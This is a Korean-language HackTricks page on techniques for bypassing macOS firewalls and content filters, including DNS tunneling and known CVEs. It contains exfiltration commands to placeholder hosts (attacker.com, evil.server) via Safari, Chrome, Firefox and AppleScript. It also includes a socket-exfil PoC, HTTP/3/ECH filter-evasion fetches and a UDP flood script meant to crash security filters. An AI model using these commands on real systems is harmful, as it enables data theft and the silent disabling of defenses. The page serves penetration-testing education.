# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>macOS 방화벽 우회

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>확인된 기법

다음 기법은 일부 macOS 방화벽 앱에서 효과가 있는 것으로 확인되었습니다.

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>허용 목록에 있는 이름 악용

- 예를 들어, 악성코드에 **`launchd`** 처럼 잘 알려진 macOS 프로세스의 이름을 붙이는 방법이 있습니다.

### <span class="translation-source-anchor" id="synthetic-click"></span>가짜 클릭

- 방화벽에서 사용자에게 권한을 요청하면 악성코드가 **허용을 클릭**하도록 합니다.

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Apple 서명 바이너리 사용**

- **`curl`** 같은 바이너리뿐 아니라 **`whois`** 같은 다른 바이너리도 사용할 수 있습니다.

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>잘 알려진 Apple 도메인

방화벽에서 **`apple.com`** 이나 **`icloud.com`** 같은 잘 알려진 Apple 도메인으로의 연결을 허용할 수 있습니다. iCloud를 C2로 사용할 수도 있습니다.

### <span class="translation-source-anchor" id="generic-bypass"></span>일반적인 우회

방화벽 우회를 시도할 때 활용할 몇 가지 아이디어

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>허용된 트래픽 확인

허용된 트래픽을 파악하면 허용 목록에 있을 가능성이 있는 도메인이나 해당 도메인에 액세스할 수 있는 애플리케이션을 알아내는 데 도움이 됩니다.

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>DNS 악용

macOS에서는 프로세스가 DNS 서버와 직접 통신하지 **않습니다** . 이름 확인은 Apple이 서명한 시스템 데몬인 **XPC**를 통해 **`mDNSResponder`** (`/usr/sbin/mDNSResponder`)가 중개하므로, 시스템에서 이루어지는 모든 조회는 요청한 프로세스가 아니라 **`mDNSResponder`에서 비롯된** 트래픽으로 호스트를 떠납니다. 따라서 방화벽은 대개 이 데몬을 무조건 신뢰합니다. 이 데몬을 차단하면 시스템 전체의 이름 확인이 중단되기 때문입니다.<sup>[[1]](#references)</sup>

이 때문에 방화벽이 악성코드 자체의 소켓을 차단하더라도 DNS는 계속 열려 있는 통신 경로가 됩니다.<sup>[[1]](#references)</sup>

1. 악성코드가 `evil.com`에 연결을 시도합니다. 악성코드 **자체의** 아웃바운드 연결은 방화벽의 검사를 받고 **차단됩니다**.
2. 대신 악성코드는 XPC를 통해 `mDNSResponder`에 `evil.com`을 **확인해 달라고** 요청합니다.
3. 방화벽은 그 결과로 발생한 쿼리를 검사하고, 신뢰받는 Apple 서명 리졸버가 요청을 보낸 것을 확인한 뒤 **허용합니다**.
4. 쿼리는 DNS 서버에 도달합니다. 공격자가 `evil.com`의 권한 DNS 서버를 운영한다면 교환의 양쪽을 모두 제어할 수 있습니다.

공격자가 해당 영역을 소유하므로 연결을 맺을 필요가 전혀 없습니다. 데이터는 **조회한 레이블** (예: `<encoded-chunk>.evil.com`)에 몰래 실려 나가고, 명령은 **응답 레코드** (TXT, A, CNAME…)에 실려 돌아옵니다. 이는 허용 목록에 완전히 등록된 프로세스를 이용하는 전형적인 DNS 터널링입니다.

권한이 없는 프로세스라면 무엇이든 데몬을 직접 구동할 수 있으므로, 경로가 열려 있는지 쉽게 확인할 수 있습니다.

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>브라우저 앱을 통해

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>프로세스 인젝션을 통해

임의의 서버에 연결할 수 있도록 허용된 프로세스에 **코드를 인젝션할 수 있다면** , 방화벽 보호를 우회할 수 있습니다.


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>최근 macOS 방화벽 우회 취약점(2023~2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>웹 콘텐츠 필터(Screen Time) 우회 – **CVE-2024-44206**
2024년 7월, Apple은 Screen Time 자녀 보호 기능에서 사용하는 시스템 전체의 “웹 콘텐츠 필터”를 무력화하는 Safari/WebKit의 치명적인 버그를 패치했습니다.
특수하게 조작된 URI(예를 들어 “://”를 이중 URL 인코딩한 URI)는 Screen Time ACL에서 인식되지 않지만 WebKit에서는 허용되므로, 요청이 필터링되지 않은 채 전송됩니다. 따라서 URL을 열 수 있는 모든 프로세스(샌드박스 내 코드나 서명되지 않은 코드 포함)는 사용자 또는 MDM 프로파일에서 명시적으로 차단한 도메인에 접근할 수 있습니다.<sup>[[2]](#references)</sup>

실제 테스트(패치되지 않은 시스템):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>초기 macOS 14 “Sonoma”의 패킷 필터(PF) 규칙 순서 버그
macOS 14 베타 기간에 Apple은 **`pfctl`** 을 둘러싼 사용자 공간 래퍼에 회귀 버그를 도입했습니다.
많은 VPN 킬 스위치에서 사용하는 `quick` 키워드로 추가한 규칙이 조용히 무시되어, VPN/방화벽 GUI에 *차단됨*으로 표시되는 경우에도 트래픽이 유출되었습니다. 여러 VPN 업체가 이 버그를 확인했으며 RC 2(빌드 23A344)에서 수정되었습니다.<sup>[[6]](#references)</sup>

빠른 유출 확인:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Apple 서명 헬퍼 서비스 악용(레거시 – macOS 11.2 이전)
macOS 11.2 이전에는 **`ContentFilterExclusionList`** 에 **`nsurlsessiond`** 와 App Store 등 Apple 바이너리 약 50개가 포함되어 있어, Network Extension 프레임워크로 구현된 모든 소켓 필터 방화벽(LuLu, Little Snitch 등)을 우회할 수 있었습니다.
악성코드는 제외된 프로세스를 실행하거나 그 프로세스에 코드를 인젝션하여, 이미 허용된 소켓을 통해 자체 트래픽을 터널링할 수 있었습니다. Apple은 macOS 11.2에서 제외 목록을 완전히 제거했지만, 업그레이드할 수 없는 시스템에서는 여전히 이 기법이 유효합니다.<sup>[[3]](#references)</sup>

개념 증명 예시(macOS 11.2 이전):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH를 이용한 네트워크 확장 도메인 필터 우회(macOS 12 이상)
NEFilter 패킷/데이터 제공자는 TLS ClientHello의 SNI/ALPN을 기준으로 필터링합니다. **QUIC을 통한 HTTP/3(UDP/443)** 및 **암호화된 Client Hello(ECH)** 를 사용하면 SNI가 암호화된 상태로 유지되어 NetExt가 흐름을 분석할 수 없고, 호스트 이름 규칙이 허용 우선 방식으로 실패하는 경우가 많습니다. 그 결과 DNS에 접근하지 않고도 멀웨어가 차단된 도메인에 연결할 수 있습니다.<sup>[[5]](#references)</sup>

최소 PoC:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

QUIC/ECH가 계속 활성화되어 있다면 호스트 이름 필터를 쉽게 우회할 수 있습니다.

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>macOS 15 “Sequoia” 네트워크 확장 불안정성(2024–2025)
초기 15.0/15.1 빌드에서는 타사 **네트워크 확장** 필터(LuLu, Little Snitch, Defender, SentinelOne 등)가 충돌합니다. 필터가 재시작되면 macOS가 흐름 규칙을 삭제하고, 많은 제품이 허용 우선 방식으로 실패합니다. 필터에 짧은 UDP 흐름을 수천 건 쏟아붓거나(또는 QUIC/ECH를 강제하면) 충돌을 반복적으로 유발할 수 있으며, GUI에는 방화벽이 실행 중이라고 표시되는 동안 C2/데이터 유출을 허용하는 공백이 생길 수 있습니다.<sup>[[4]](#references)</sup>

빠른 재현 방법(안전한 실험용 컴퓨터):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>최신 macOS를 위한 도구 사용 팁

1. GUI 방화벽이 생성하는 현재 PF 규칙 검사:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. 이미 *발신 네트워크* 권한을 보유한 바이너리 열거(기존 권한을 이용할 때 유용):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Objective-C/Swift에서 자체 네트워크 확장 콘텐츠 필터를 프로그래밍 방식으로 등록합니다.  
   패킷을 로컬 소켓으로 전달하는 최소 루트리스 PoC는 Patrick Wardle의 **LuLu** 소스 코드에서 확인할 수 있습니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [DEF CON 26 - Patrick Wardle - Fire & Ice: macOS 방화벽 만들기와 무너뜨리기](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Apple 웹 콘텐츠 필터 우회로 차단된 콘텐츠에 무제한 접근 가능(CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple, 앱의 방화벽 보안 우회를 허용했던 macOS 기능 제거 - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [macOS Sequoia 업데이트 후 사이버 보안 제품 작동 중단 - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [네트워크 보호를 사용해 macOS가 악성 사이트에 연결하지 못하도록 방지 - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [macOS 14 Sonoma 방화벽 버그 수정! - Mullvad VPN 블로그](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
